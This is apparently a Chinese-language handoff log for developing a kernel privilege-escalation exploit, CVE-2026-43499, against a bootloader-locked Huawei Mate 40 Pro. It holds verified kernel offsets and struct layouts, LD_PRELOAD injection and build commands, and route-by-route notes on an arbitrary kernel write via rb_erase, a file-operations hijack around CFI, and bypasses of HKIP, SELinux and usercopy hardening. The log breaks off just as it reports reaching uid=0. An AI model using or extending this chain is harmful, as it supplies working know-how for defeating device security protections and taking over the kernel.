# NOH-AN00 临时 root 攻关 Handoff（最新，2026-12-01 20:30）

> 一句话：**任意内核写已实证**（rb_erase 写 perf sysctl 多次成功），
> GhostLock 悬空链完整跑通，但**写 `ashmem_misc.fops` 的劫持始终不可见**，
> 因此 CFI/arb R/W 与最终 `uid=0` 尚未拿到。
>
> 本文件汇总**所有试过的路线与结果**，接替 `NOH-KernelCompare/HANDOFF.md`（那份是拿到内核镜像之前的旧记录）。

---

## 0. 设备与内核事实（实测）

| 项 | 值 |
|---|---|
| 型号 | NOH-AN00（Mate 40 Pro 5G），Kirin 9000 |
| 系统 | HarmonyOS 4.0.0.136(C00E116R7P6)，Android 12 / API 31 |
| 内核 | `Linux version 5.10.43 (HarmonyOS@localhost) #1 SMP PREEMPT Fri Apr 26 13:41:53 CST 2024`，clang 12.0.7 |
| 关键配置 | `CONFIG_CFI_CLANG=y`（permissive 关闭）、HKIP 开启、SELinux Enforcing、`CONFIG_HW_FUTEX_PI=y` |
| 状态 | BL 锁定、零售版、可正常开机、shell `uid=2000` |
| ADB | `adb` |

设备 `/proc/version` 与固件内核 build 字符串完全一致 → **固件内核就是设备内核**，符号/偏移可直接使用。

---

## 1. 已获取资产

| 资产 | 位置 | 说明 |
|---|---|---|
| 完整固件 | `NOH-firmware\华为Mate40Pro_NOH-AN00 104.0.0.136(C01E116R11P6)_...zip` | 6.74GB，完整 |
| 内核镜像 | `NOH-firmware\Image.raw` | 73.5MB arm64 Image（boot 头 gzip 解出） |
| ELF | `NOH-firmware\Image.elf` | vmlinux-to-elf 转换 |
| 符号表 | `NOH-firmware\Image.nm.txt` | **212,959 个符号**（llvm-nm） |
| 目标偏移表 | `NOH-firmware\target.conf` | 48 键，相对 `_text=0xffffffc010000000` |
| 生成脚本 | `NOH-firmware\gen_target_conf.py` | 符号 → TGT_* 映射 |
| LIO 源 | `LIO-clean\`（含 `01_exploit`） | 同一 CVE 的实战版本 |
| 990 root 包 | `Downloads\990-5.10.43-ROOT.7z` | 旧的 990 备份，无新原语 |

---

## 2. 关键偏移（全部经反汇编/符号验证）

### 2.1 文本/数据（相对 `_text`）

```
ashmem_misc             0x03b875c8   （miscdevice：minor=0xFF 动态、name="ashmem"、fops=+0x10）
ashmem_misc.fops        0x03b875d8
ashmem_fops             0x030f6c98
ashmem_ioctl            0x01126d360   cfi_jt 0x02629178
ashmem_open             0x0126e3b0    cfi_jt 0x02629a78
ashmem_release          0x0126e440    cfi_jt 0x02629a7c
ashmem_mmap             0x0126e184    cfi_jt 0x026231c8
configfs_read_file      0x005a7d80    cfi_jt 0x02621b44
configfs_read_bin_file  0x005a8784    cfi_jt 0x02621b48
configfs_write_bin_file 0x005a8c84    cfi_jt 0x026257d0
simple_read_from_buffer 0x0104cf71c
init_task               0x036e4940
init_cred               0x036f46d0
root_task_group         0x03d1c780
init_uts_ns             0x036e4728
file_systems            0x03e43f48
selinux_state           0x03e57fe8
sysctl_perf_event_paranoid 0x036d3594
cpu_possible_mask       0x036d2e08
_sdata                  0x036c3000
__bss_stop              0x04328910
__bss_start/_edata      0x03d15008
g_proc_items            0x04323508
```

### 2.2 struct task_struct（NOH 与 WLZ/LIO 差 -0x40）

```
prio            0x124
normal_prio     0x12c
real_cred       0x7b8
cred            0x7c0
pi_lock         0x894
pi_waiters      0x8a8
pi_top_task     0x8b8
pi_blocked_on   0x8c0
```

### 2.3 struct rt_mutex / rt_mutex_waiter

```
rt_mutex: wait_lock 0x00, waiters 0x08/0x10(rb_node/rb_leftmost), owner 0x18
waiter:  tree_entry 0x00, pi_tree_entry 0x18, task 0x30, lock 0x38,
         wake_state 0x40, prio 0x48, deadline 0x50, size 0x58
```

### 2.4 struct configfs_buffer（反汇编确认）

```
count 0x00, pos 0x08, page 0x10, ops 0x18, mutex 0x20,
needs_read_fill 0x40, bin_buffer 0x48, bin_buffer_size 0x50, cb_max_size 0x54
```

### 2.5 ashmem（源码 + 反汇编确认）

```
struct ashmem_area: name 偏移 0
ASHMEM_NAME_PREFIX "dev/ashmem/" 长度 11（反汇编：add x0, x20, #0xb; bl strscpy）
ashmem_open 不覆盖 file->f_op，设置 private_data=asma、memcpy name=prefix
真实 ashmem_fops: .read=NULL, .read_iter=ashmem_read_iter, .llseek=ashmem_llseek
```

---

## 3. 路线清单（全部试过）

### R1 原始 IonStack-HW（WLZ 目标）直接跑 NOH
- 做法：`IonStack-HW` 默认 WLZ-AN00 target，LD_PRELOAD 注入
- 结果：KernelSnitch/页捕获/链都能跑，但写不落地（当时 target 表是 WLZ 的）
- 结论：必须替换为 NOH 偏移表

### R2 用麒麟 990 的符号表猜偏移
- 结果：部分命中（ashmem_misc），`init_uts_ns`/`file_systems` 不命中
- 结论：段偏移不同，不能靠猜

### R3 设备符号泄漏通道枚举
- 试过：`/proc/kallsyms`、kcore、vmallocinfo、iomem、vmcoreinfo、BTF、dmesg、modules
- 结果：全部被 SELinux 拒绝
- 结论：符号只能从固件取（后来成功）

### R4 KASLR slide（trace 泄漏）
- 做法：`sched_blocked_reason` trace 的 `worker_thread+0x608`，worker 符号偏移 0x105220
- 结果：每 boot 精确算出 base（`trace_dump` 工具）
- 结论：✅ 稳定可用

### R5 pselect stamp 几何
- 反汇编：do_futex 的 waiter at `x29-0xe0` = SP_entry-0x140；core_sys_select 的 stack_fds = S-0x200
- 结果：X = 0x30（数学证明）；三缓冲（rfds/wfds/efds）把可控窗口扩到 120 字节
- 结论：✅ 几何正确；但 waiter+0x48 的 prio 超出 120 字节窗口，无法 stamp

### R6 fake_task 偏移修正
- 发现 NOH 的 pi 区比 WLZ 早 0x40（pi_lock 0x894、pi_blocked_on 0x8c0…）
- 结果：已更新 target.h/util.c
- 结论：✅

### R7 悬空窗口分析 → 两次 requeue（核心突破）
- 问题：CVE 的 EDEADLK 回滚后，waiter 超时会用正确身份清掉 `pi_blocked_on`
- 解法：
  1. 第一次 `CMP_REQUEUE_PI` 制造死锁环 → EDEADLK 回滚（摘掉 proxy waiter，留下悬空）
  2. owner 用 300ms 轮询 `LOCK_PI(chain)`，main 置释放标志 → owner 释放 `pi_target`（owner=NULL、无 waiters）
  3. 第二次 `CMP_REQUEUE_PI` → `try_to_take_rt_mutex` 的 `takeit` 路径（不清 pi_blocked_on）→ `requeue_pi_wake_futex` 唤醒 waiter（`q.rt_waiter=NULL`，返回路径跳过 cleanup）
- 实测：`first EDEADLK=35` → `second ret=1` → `WRPI returned errno=0`
- 结论：✅ **悬空指针保留到 pselect stamp 之后**

### R8 consumer 触发门控
- 加了 `/proc/self/task/<tid>/syscall == 72 (pselect6)` 检查
- 结果：稳定触发，但**命中率下降**（带门控 0/3，去门控 2/3）
- 结论：默认用 `EXP_NO_SYSCALL_CHECK=1` 跑

### R9 任意写验证（oracle）——已实证
- 方法：`WRITE_OFF=0x36d3594 PARENT_OFF=0x2a00`，读 `/proc/sys/kernel/perf_event_paranoid`
- 命中记录（perf 变成 payload 地址低位）：
  `952376192`、`-1051878528`、`-792224896`、`607755136`、`971512704`、`-1916757120`、`1874336640`、`1001521536`
- 结论：✅ **rb_erase 任意内核指针写成立**

### R10 fake_w0 接线（让链走到 rb_erase）
- 问题：链在 `+0x248` 读 `lock->waiters.rb_leftmost`，为 0 直接放弃
- 解法（LIO 接线）：`LOCK_OFF+0x08/0x10=fake_w0`、`+0x18=fake_task|1`；fake_w0 的 pi_tree 三字 = 写值
- 证据：
  - 非法 `waiter->lock` 注入 → panic `pc: rt_mutex_adjust_prio_chain+0x1f8`，地址=注入值（证明链消费 stamp）
  - 非法 `write_right` → panic `pc: rb_erase+0x8c`（证明到达 rb_erase）
- 结论：✅

### R11 CFI 任意读（configfs）——未成功
试过的子路线：
1. `configfs_read_file`：`simple_read_from_buffer(buf,count,ppos,buffer->page,buffer->count)`；
   `buffer->count` 在 asma+0（前缀 "dev/ashm" 巨大值），理论上可用；实测 pread 恒为 0
2. `configfs_read_bin_file`：改用 `bin_buffer`/`bin_buffer_size`（blob 可控）；实测仍 0
3. ashmem 前缀：先按 mainline 改 7，后经源码/反汇编确认 NOH 是 **"dev/ashmem/" = 11**，已改回
4. blob 尺寸按前缀动态计算（77/57 字节）
5. mutex 毒化诊断：poison `buffer->mutex.owner` 后 pread 仍 0ms 返回 → 处理器未被调用

### R12 劫持判定器（NULL read）
- 做法：`FAKE_FOPS_NULL_READ=1` 让 `.read`/`.read_iter` 都为 0
- 判定：未劫持 → 真实 ashmem_read_iter → pread=0；已劫持 → VFS 返回 -EINVAL
- 实测：**生产轮全部 ret=0**（十余次），从未出现 -1
- 结论：`ashmem_misc.fops` 的写不可见

### R13 变量隔离（parent vs target）
- `WRITE_OFF=0x36d3594 PARENT_OFF=0x1000`（父指针=fake_fops）→ **命中**（perf=1001521536）
- 结论：父指针/fake_fops 路径没问题，失败在**目标地址**（ashmem_misc.fops）

### R14 HKIP 假设
- 观察：写 perf 能持久，写 fops 不可见
- 假设：华为 HKIP 对已注册驱动的 fops 指针做完整性还原
- 依据：LIO 源码有专门的 `lio_hkip_gate.h`/`hvc_rw.c`（HKIP 位、XID root、hvc 调用）
- 状态：**未验证**（需要能读回 fops 的手段）

### R15 LIO 直接链移植
- 做法：新建 `LIO-NOH-104.0.0.136` target（48 键 NOH 偏移），编译 `preload.so`（247KB）+ `lio_su` + `su_daemon`
- 运行：KernelSnitch、pile-up、碰撞、pselect CFI 路由都能跑；`cfi pre-read fops=0`，与本家问题一致
- 结论：LIO 链在 NOH 上同样卡在写/读不可见

### R16 其它失败/诊断记录
- `ENOTTY` 假阳性：干净设备 `/dev/ashmem` 标准 ioctl 就返回 ENOTTY
- `usercopy: Kernel memory exposure attempt ... from kernel text (offset 0x2620088, size 4)` → HARDENED_USERCOPY，读取指针落到 cfi_jt 区
- `hck_dfx_bbox_merr_show_regs`：HOG 1024 + 双跑触发华为 MERR 看门狗重置
- 同 boot 双跑不可行（第二跑必崩）
- stamp 未命中会 panic `rt_mutex_adjust_prio_chain+0x1f8`（lock=0）

### R17 Plan B（用户提供流程）
- A1 改动已应用并核对符号：
  - `DATA_DUMP_LO=0x036c3000`（= `_sdata`）
  - `DATA_DUMP_HI=0x04328910`（= `__bss_stop`）
  - `scr_prefer[] = {0x4325000,0x4326000,0x420d000,0x420e000,0x406d000,0x406e000}`
- 重编三件套（cve.so 4.6MB 含内嵌 hu、hu、target.conf）并推送
- 6 boot 生产循环：3 次完整链路全部 `cfi misc_fops mismatch ret=0`，从未出现计划期望的 `cfi write ret=35`
- 结论：A1 改动影响后续阶段，不改变"fops 写不可见"这一前置阻塞

---

## 4. 当前可用命令模板

### 4.1 构建（Windows + NDK r27c）

```
exp64 : $cc -O2 -Isrc -I$td -fno-pie -pthread $td/exp64/main.c $td/exp64/stack.c -static -pthread -o build/embed/cve_exp64_arm64
hu    : $cc -O2 -Isrc -I$td -fno-pie -pthread $td/hu.c -static -pthread -o build/embed/hu_arm64
.so   : $cc -fPIC -O2 -Isrc -I$td $srcs -shared -o build/WLZ-AN00/bin/cve-2026-43499 -pthread -ldl
```

### 4.2 每 boot 生产注入（已验证变量）

```
env LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 EXP_SYNC_LOG=1 \
  SLIDE_BASE=0x$hex HOG_MB=1024 TWO_REQUEUE=1 EXP_NO_SYSCALL_CHECK=1 \
  ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=1 \
  SVC_PERM=0 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true
```

### 4.3 oracle（验证写命中）

```
WRITE_OFF=0x36d3594 PARENT_OFF=0x2a00
# 跑完：cat /proc/sys/kernel/perf_event_paranoid ≠ -1 即命中
```

### 4.4 劫持判定

```
FAKE_FOPS_NULL_READ=1
# 看 exp 日志 "cfi misc_fops mismatch ret=...":
#   ret=-1 → 已劫持；ret=0 → 未劫持/写未命中
```

---

## 5. 当前阻塞与下一步候选

### 阻塞
`ashmem_misc.fops`（0x03b875d8）的写不可见：链完整、父指针正常、目标结构验证正确，
但 fops 始终是真实 ashmem_fops。

### 下一步候选（按优先级）

1. **验证 HKIP 还原**
   - 找一个能观测"ashmem_misc 结构其它字段"的通道：如写 `ashmem_misc.name`(+0x8) 后读 `/proc/misc`（已设计，未完成）
   - 若 name 也被还原 → HKIP 确证
2. **读 LIO 的 HKIP gate**
   - `LIO-clean/01_exploit/src/lio_hkip_gate.h`、`hvc_rw.c`：hvc 调用、XID root 位、HKIP 位图
   - 对比我们分支缺失部分
3. **换目标**
   - 写 HKIP 不保护的 cred/task 域（需要 task 地址泄漏）
   - 地址泄漏候选：KernelSnitch 扩展到 task_struct cache；或从 trace 找 task 指针（目前未找到）
4. **提高命中率**
   - 目前每 boot 一次、命中率波动大（曾 2/3，也曾 0/4）
   - 可试：不同 HOG、启动后等待时间、CPU 亲和性

---

## 6. 文件索引

```
IonStack-HW/src/targets/WLZ-AN00/
  target.h            偏移宏（DATA_DUMP_*、scr_prefer 相关、fake_task 等）
  util.c              payload 构建（fake_lock/fake_w0 接线、configfs 读写 blob、日志）
  fops.c              CFI 阶段（预读、写探测、hijack lseek 探针、CFI_IGNORE_PREREAD）
  main.c              主编排（WRITE_OFF/READ_PRIM/HOLD、pselect stamp 调用）
  exp64/main.c        64 位编排（两次 requeue、waiter/owner/consumer、syscall 门控）
  exp64/stack.c       pselect stamp 实现（三缓冲、X=0x30）
  selinux_spoof.c     scr_prefer
  hu.c                用户态 relay 客户端
NOH-firmware/         Image.raw/elf/nm、target.conf、gen_target_conf.py
NOH-Probe/logs/       全部实验日志（oracle、detector、planB、single 等）
```

---

## 7. 历史文档

- `NOH-KernelCompare/HANDOFF.md`：拿到内核镜像之前的早期记录（结论已过时，仅作历史参考）
- `NOH-KernelCompare/VERDICT.md`、`A_RESULT.md`、`ADAPT_PLAN.md`
- `LIO-clean/`：LIO 实战源码与文档

---

## 8. 外部情报（2026-12-01 新增，重要）

### 8.1 P40 Pro (ELS-AN00, Kirin 990, 5.10.43) —— 已拿到非持久 uid-0

仓库：https://github.com/xiaquwan1001/P40pro-ghostlock

- L1 零写泄露：perf_event_paranoid=-1，shell 域可 perf_event_open ⇒ 采样同时拿到 KASLR slide 与 current（task_struct）
- 写原语：sysctl_perf_event_paranoid -1→0 落盘（leaf-zero 伪锁；带值写要求目标前 16B 为 0）
- 读原语：random/uuid 的 ctl_table（data 指针重定向）当读出口；读 A 不改 A，但会把 uuid 指针写到 A+8
- 终点：task->cred=init_cred 会因 init_cred.security(+0x78)=NULL 在第一个 LSM hook oops；
  最终改为「保持 u:r:shell:s0 域 + 只换当前 cred 的 uid/caps」⇒ uid-0
- HKIP 结论：白名单位图 critdata 受保护、写被静默丢弃；HKIP 判在 cred 变更（setgroups/setuid 处）
- P40 设备偏移（仅其镜像）：pid=0x640、real_cred=0x7f8、cred=0x800、comm=0x808；init_cred=0x134a46a0；random/uuid ctl_table=0x3acb8c0

### 8.2 上游 IonStack-HW（WLZ-AN00 官方支持）

仓库：https://github.com/qwe28256/IonStack-HW

- CFI pread==0 = 真实 ashmem EOF = misc.fops 未被改 ⇒ not_hijacked；实测同样 boot 内重试可命中（不是 HKIP）
- fake_task 加固：__state(+0x18)=0、on_rq(+0x4a4)=0、cpus_ptr(+0x4a8)=cpu_possible_mask
- 崩溃表：scratch 页落在大对象内 → 选孤立 padding 页；CFI-fail panic = fail 路径漏恢复已落地的假 fops
- 成功路径：attempt=1/16，约 15–18s；hu -c id → uid=0(root) context=u:r:shell:s0
- 已知限制：slab 读被 HARDENED_USERCOPY 阻断；configfs 读 vmemmap 会 fault（pipe phys-rw 不可行）

### 8.3 Mate60 Pro (HarmonyOS 4.2.0.215) 经验（用户提供）

- 链路：perf 泄 KASLR → CVE-2026-43499 悬垂 waiter → sigreturn 伪帧 + fpsimd 512B 拷贝区伪造 waiter（不是 pselect fd_set）→ rb_erase 8B 写 → 覆写 misc.fops 为 ashmem 假表（.read=configfs_read / .write=configfs_write_bin）→ kread/kwrite 台
- HKIP 以页为单位保护，不可能只保护 fops 而维持 miscdevice 链表正常；如果 panic，多半是假 fops 中函数指针布置错误，不是 HKIP 专门拦截 fops
- HKIP 会在非 root UID 提前拥有 permitted caps 时，在第一个 setgroups 处 SIGKILL 子进程（见 kernel drivers/hhee/hkip/critdata.c）
- HKIP 唯一可写字段：cred->cap_effective(+0x38)（写入 41 caps）⇒ setuid(0)（cap_task_fix_setuid 恒返 0 放行）
- L5：cred->security→sid = u:r:init:s0

### 8.4 对本项目的直接含义

1. 不要再用 HKIP 解释 fops 写不可见——更可能是写没落地或假 fops 布局错
2. 同 boot 重试是上游验证过的路径（我们的多轮跑崩是 MERR/内存压力，不是重试本身错）
3. 新读原语候选：random/uuid ctl_table（已实现 PARENT_ADDR 支持并做了自测，但任意 parent 写至今未观察到落地）
4. 新终点候选：只改 cred->cap_effective + setuid(0)，绕开 init_cred.security=NULL 的 LSM oops

---

## 9. 2026-12-01 晚补充（HKIP 页保护 + perf 寄存器排除）

### 9.1 写入目标的段属性与 HKIP 页白名单
- 核对了 ELF 段：perf_event_paranoid / random_table / boot_id / ashmem_misc / init_uts 全部在 .data/.bss，
  且都不在 `__start_ro_after_init..__end_ro_after_init`（仅 0x2820000-0x2823718）——排除只读保护
- 观察：只有 perf（0x36d3594）能写；uuid ctl_table（0x3b4ea98）、boot_id（0x3e87a64）、ashmem_misc（0x3b875d8）写不可见
- 与 P40 仓库结论吻合：**HKIP 的 critdata 白名单位图按页保护，写入被静默丢弃**
  - 因此不必再怀疑"HKIP 专门保护 fops"；它保护的是整页
  - 静态数据页大多在保护范围内，必须转向 **slab/堆对象**（动态页不在静态位图里）

### 9.2 perf 寄存器泄漏在 NOH 上不可用
- `PERF_SAMPLE_REGS_INTR` 掩码上限为 33 位（0x1ffffffff = X0-X30 + SP + PC）；34 位会 EINVAL
- 实测 software/hardware 事件：sample 记录 abi=2、**nr=0、寄存器全 0**（size=296 预留了 33 个 reg slot）
- 结论：本内核（HM4）对 perf 采样寄存器做了清零处理 ⇒ P40 的 "perf 泄 current" 方法在 NOH 不可复用
- system-wide（pid=-1）被 SELinux 拒（EACCES）

### 9.3 下一步（slab 方向）
1. 需要一个 **slab 对象地址泄漏**：KernelSnitch 已能泄 mm_struct 地址（线性映射/slab）
2. 候选思路：
   - 用任意写修改已泄漏 mm_struct 的某字段，制造可控的 copy_to_user/读出口
   - 或找一条不依赖静态数据页的读原语（pipe/pipe_buffer 需 vmemmap 读，已被 HARDENED_USERCOPY 否决）
   - 或按 Mate60 路径：先拿到 task 地址（perf 不可用后需另寻），改 cred->cap_effective + setuid(0)

### 9.4 其它泄漏通道排查（2026-12-01 深夜）
- tracefs 里 kmem 事件（kmem_cache_alloc 等）存在，但 enable/format 均被 SELinux 拒；`tracing_on` 可写，无法新增事件
- sched 事件格式逐个核对：sched_switch/sched_wakeup/sched_waking/sched_pi_setprio 等只有 comm/pid/prio/state，
  **没有 task_struct 指针字段**（sched_switch 的 cpus_mask 是位图值，不是 task 指针）
- perf `PERF_SAMPLE_REGS_INTR`：33 位掩码可用，但内核返回 abi=2、nr=0、寄存器全 0（HW4 清零）
- system-wide perf 被 SELinux 拒
- 当前唯一可用泄漏：KernelSnitch 的 mm_struct 地址（slab/线性映射）

### 9.5 fake_task 偏移修正（2026-12-01 22:00，重要）
- 用 `try_to_wake_up` 反汇编确认 NOH 真实偏移：`ldr w8,[x19,#0x464]`、`ldr x8,[x19,#0x468]`
- 即 NOH：`on_rq=0x464`、`cpus_ptr=0x468`（WLZ 是 0x4a4/0x4a8，整体 -0x40 位移）
- `sched_task_group` 相应改为 `0x408`（WLZ 0x448 - 0x40）
- 之前 fake_task 写的是错误偏移 → 唤醒 fake_task 时 `try_to_wake_up → set_task_cpu` 崩溃（pstore 已证实）
- 修复后已重编推送；CFI 阶段可以完整跑完（观察到 `cfi misc_fops mismatch ret=0`）
- 仍待解决：写窗口命中率（oracle 在 HOG=384/512 下约 50% 命中）
- 同 boot A/B（HOG=384）：oracle 命中后紧接生产轮，第二次运行出现 `exp_stack_once got=-1 errno=13 (EACCES)`
  → 需要两次运行之间更长的清理/等待，或避免 pkill

### 9.6 2026-12-01 22:30 设备稳定性恶化
- HOG 256：3 轮中 1 轮跑完 CFI（ret=0），2 轮 MERR
- HOG 384/512：oracle 命中约 50%，但生产轮常被 MERR 杀死
- HOG 0 / 128：启动后 15-25 秒即被 MERR 杀死（比大 HOG 更快）
- 崩溃签名固定为华为 BBOX/MERR：`hck_dfx_bbox_ipi_cpu_stop` / `dfx_ipi_cpu_stop`，
  pstore 中能看到 comm="true" 的 exploit 进程
- 结论：MERR 与 HOG 大小无关，是 KernelSnitch 页操作本身触发的设备级内存保护；
  连续崩溃后设备进入更易触发状态
- 建议：让设备断电冷却一段时间再试；或改用 LIO 构建（不同的页操作实现）做对照

---

## 10. 2026-12-01 晚重大进展：无特权页捕获审计（perf tracepoint + pfn 过滤器）

### 10.1 能力发现
- tracefs 被 SELinux 拒（kmem 事件的 id/format 不可读），但 **perf_event_open 的 PERF_TYPE_TRACEPOINT 计数器可打开**
- 有效 tracepoint ID 通过扫描获得（sched_blocked_reason=63 等）
- 试出 NOH 的页计数 tracepoint：
  - `mm_page_alloc` = **id 254**（无过滤时 8MB 触碰 counted 2052）
  - `mm_page_free`  = **id 257**（munmap 8MB counted 2053）
  - （212/258 是 mm_page_free_batched 一类，不适用于 slab 页 buddy 释放）
- perf 事件过滤器 `PERF_EVENT_IOC_SET_FILTER` 可用，`pfn == 0x...` 被接受且**真的按 pfn 过滤**（pfn==0 时计数为 0）

### 10.2 实施
- `util.c` 新增 tpaudit：
  - 泄漏 mm_struct 后由 `base - P0_PAGE_OFFSET` 算 pfn
  - 打开 alloc/free 两个 pfn 过滤计数器
  - 在 `pre-leak-close / leak-closed / absorb / drained / sent / hold-end` 各阶段读计数
- 观测结果（正确 ID 时）：
  - `drained: free=+1`（泄漏页被 SLUB discard 进 buddy）
  - `sent: alloc=+1`（我们的 skb spray 重新捕获了该页）
- **相关性验证（关键）**：
  | boot | 捕获 | oracle 写 perf |
  |---|---|---|
  | 1 | +1 | 186620800 ✓ |
  | 2 | +1 | 205724544 ✓ |
  | 4 | +0 | -1 ✗ |
  → **捕获成功 ⟺ 写落地**

### 10.3 捕获门控（capture gate）
- 在 `sent` 阶段检查 `tp_page_audit_captured()`：
  - 未捕获 → `abort_prepare_kernel_page()` 干净重试（不再带着无效 payload 去触发）
  - 捕获成功 → 打印 `tpaudit: capture verified, payload page is ours` 并继续
- 实测门控生效：失败轮不再崩溃，捕获轮正常进入链与 CFI 阶段

### 10.4 新发现的问题：fake_task/INIT_TASK 唤醒导致 set_task_cpu BUG
- 捕获成功后触发链，CFI 阶段前设备崩：pstore 为 `set_task_cpu+0x278`（`brk #0x800` = BUG），
  条件来自 `cpu_online(new_cpu)` 检查（Huawei 把 WARN 改成 BUG）
- 对照实验 `W0_TASK_FAKE=1`（把 fake waiter 的 task 从 INIT_TASK 改为 payload 内 fake_task）：
  - 设备**不再崩溃**，CFI 阶段完整跑完
  - 但链不再写 fops（`cfi misc_fops mismatch ret=0`）
- 结论：写路径需要 INIT_TASK 接线，崩溃发生在某次唤醒（fake_task/init_task）的 set_task_cpu；
  需要补齐 fake_task 的 sched 字段（wake_cpu/sched_class/flags 等）或让唤醒走安全路径

### 10.5 下一步
1. 反汇编 set_task_cpu 的 BUG 调用点，确定被唤醒任务的 new_cpu 来源
2. 给 fake_task 补 sched 相关字段（或改 waiter->task 为真实可唤醒任务）
3. 在保持写命中的前提下消除崩溃 → CFI 阶段即可建立 kread/kwrite
4. 劫持后**立即恢复 ashmem_fops**（ALN 同款做法），避免系统 ashmem 被破坏

---

## 11. 参考资料消化清单（2026-12-02 00:10）

### 11.1 zfgysyuef/CVE-2026-43499-ALN（Mate60 Pro / ALN-AL00）
已读：
- README（链路、BakaSU、HKIP 相关限制）
- src/aln_heap.c：kread/kwrite 实现（窗口 + ppos、no_zeros/zero_at 的 strscpy 处理）、
  data alias、verify_rw（建立私有 fd 后**恢复全局 ashmem_fops**）、fops 槽位偏移
- src/exploit.c：perf_event_open 覆盖 stale waiter（attr+0x18，len 0x78）、
  sched_setattr 触发、wake 同步、init_task 遍历 task 链（STOCK_TASKS_OFF）
- docs/bakasu-cfi-build.md、v5/v6/v7：ALN 的 task 偏移（pid 0x7e0/cred 0x9c0/comm 0x9d0）、
  KO 构建约束、HKIP 相关行为
- tools/aln_stock_oneclick.py（未细读）

ALN waiter 布局（q[11]）：
```
0x00 write_value, 0x08 write_target, 0x30 task(init_task 镜像VA), 0x38 lock(fake_lock),
0x40 (PRIO<<32)|3  →  wake_state@0x40=3, prio@0x44
0x48 deadline, 0x50 0
```
**NOH 不同**：反汇编 rt_mutex_adjust_prio_chain 确认 NOH 访问 0x40/0x44/0x48/0x50，
与 P40 记录的厂商扩展一致：qos@0x40、flag@0x44、prio@0x48、deadline@0x50（无 ww_ctx）。

### 11.2 M60P_223.rar（已解包到 NOH-Probe/m60p）
内容 = ALN 一键包：
- bin/aln-ghostlock (1.5MB)、aln-su-daemon、bakasu-custom.ko、BakaSU.apk、libksud.so、su
- platform-tools（adb/fastboot）、run.bat（87KB，内嵌 PowerShell 启动器）
- README：仅保证 HarmonyOS 4.2.0.223
价值：参考二进制与启动流程；设备相关（ALN），不能直接用于 NOH。

### 11.3 kernel_OS3 / kernel_OS2
- 均为「内核容器 + 原始 Image + 小 ELF(0x5b0)」格式；**无符号表、无 DWARF**
- 版本：OS3 = Linux 5.10.43（构建者 misaka1145@y9000p，clang 12.0.4）；
  OS2 = Linux 4.14.116 同构建者
- 非华为官方构建，与 NOH stock 内核（#1 SMP PREEMPT Apr 26 2024）不同源，
  且无符号 ⇒ 对本项目仅有间接参考价值（不能直接核 NOH 偏移）

### 11.4 已应用到我们代码的点
1. configfs blob 的 strscpy 处理（与 ALN 相同的 no_zeros + zero_at）——已一致
2. kread/kwrite 的 24-bit 窗口 + ppos 编码——已一致
3. 劫持后恢复全局 ashmem_fops——待实现
4. 用 init_task 遍历 task 链找自己——有 ARW 后实施
5. 页捕获审计（tracepoint 254/257 + pfn 过滤）——已实现并验证
6. waiter 布局核对（NOH 专用 0x40/0x44/0x48/0x50）——已确认

### 11.5 当前卡点
捕获成功后的唤醒路径崩溃（pstore: set_task_cpu+0x278 BUG，brk #0x800）。
已试：
- W0_TASK_FAKE=1 → 不崩但链不写
- W0_FLAG=3（仿 ALN wake_state=3）→ 仍崩
下一步：反汇编 set_task_cpu 的 BUG 前置条件，定位被唤醒任务与 new_cpu 来源；
或从 try_to_wake_up 反汇编确认 NOH 的 __state/wake_cpu 偏移后补全 fake_task 字段。

---

## 12. 2026-12-02 凌晨：lseek 探测致命 bug + 捕获门控实战

### 12.1 根因：CFI failure 来自我们自己的 lseek 探测
pstore 原始崩溃（pid=explot 进程）：
```
CFI failure (target: [<ffffffed09c075d8>] ...):
  __cfi_slowpath
  ksys_lseek+0x108
```
target = ashmem_misc.fops 地址 = 我们的 write_target。

链条：
1. rb_erase 写入 `*ashmem_misc.fops = fake_fops`（劫持成功）
2. `__rb_change_child` collateral 把 write_target（ashmem_misc.fops 地址）写进
   `fake_fops+0x08` = `.llseek` 槽
3. `fops.c` 里早期加的 "cheap hijack detector" `lseek(fd,0,SEEK_SET)` 调用
   `file->f_op->llseek` → 数据地址 → CFI failure → rdr 系统错误 → panic

结论：**此前所有"捕获成功"的轮次其实都劫持成功了，是我们自己的 lseek 探测把内核打崩**。
已删除该探测（fops.c:355-364 区域），改为只用 configfs pre-read 判定。

### 12.2 捕获门控实战
- 新增 `tp_page_audit_captured()`：sent 阶段 alloc 增量 ≥1 才继续
- 未捕获 → `abort_prepare_kernel_page()` 干净重试
- 新增 `KERNEL_PAGE_TRIES` 环境变量限制内部重试次数（默认 72）
- 实测：捕获失败的轮次不再崩（干净 abort）；失败轮会重试
- 捕获率强烈依赖 boot 状态：
  - 23:xx 相关测试：2/3 boot 首次捕获成功
  - 00:4x-01:0x：连续 15+ 轮全部 "not captured"（drained free=+1 但 sent alloc=+0）
- 说明：页确实被 SLUB 释放到 buddy，但我们的 skb spray 没抢到（或其它上下文抢走，
  perf 计数只统计本任务上下文）

### 12.3 当前状态一句话
劫持机制、CFI 阶段准备、捕获审计全部就绪；唯一卡点是**本机当前状态的捕获成功率**。
下一步：调回收参数（SKB_RECLAIM_PAIRS / absorbs / HOG）或在好状态 boot 上多试。

### 12.4 2026-12-02 02:10 捕获率调参记录
- 32-pair spray（SKB_RECLAIM_PAIRS 8→32，96 次 send）：5/5 仍 "not captured"
  （drained free=+1 但 sent alloc=+0）
- 每 boot 6 次重试的猎捕：boot5 重试 4 次仍全 miss；其余 boot 崩溃
- 大吸收（10000/12000 页）+ HOG 256/384：OOM 崩溃，不可用
- 结论：当前设备状态下 skb spray 抢不到被释放的页（可能被其它上下文抢先分配，
  perf 计数只统计本任务上下文）；捕获与否高度依赖 boot 状态
- 后续：继续 per-boot 猎捕好状态 boot；或改回收策略（不同 migratetype/顺序）

---

## 13. 2026-12-02 凌晨：CFI 任意读写打通 + uid=0 达成（里程碑）

### 13.1 两个致命 bug 修复后 CFI 阶段成功
1. `configfs_read_bin_file` 会无条件解引用 configfs 专用 dentry->d_fsdata（+0x50 空指针）
   —— 在 ashmem 节点上必崩。改用 `configfs_read_file`（needs_read_fill=0 时不碰 dentry）。
2. 劫持窗口内做太多操作会让系统其它进程踩 configfs 逻辑崩溃。
   改为 **pre-read 确认劫持后立即恢复 ashmem_misc.fops**（early restore），我们的 fd 保留私有假 f_op。

### 13.2 实测日志（postcfi run）
```
[*] tpaudit: capture verified, payload page is ours
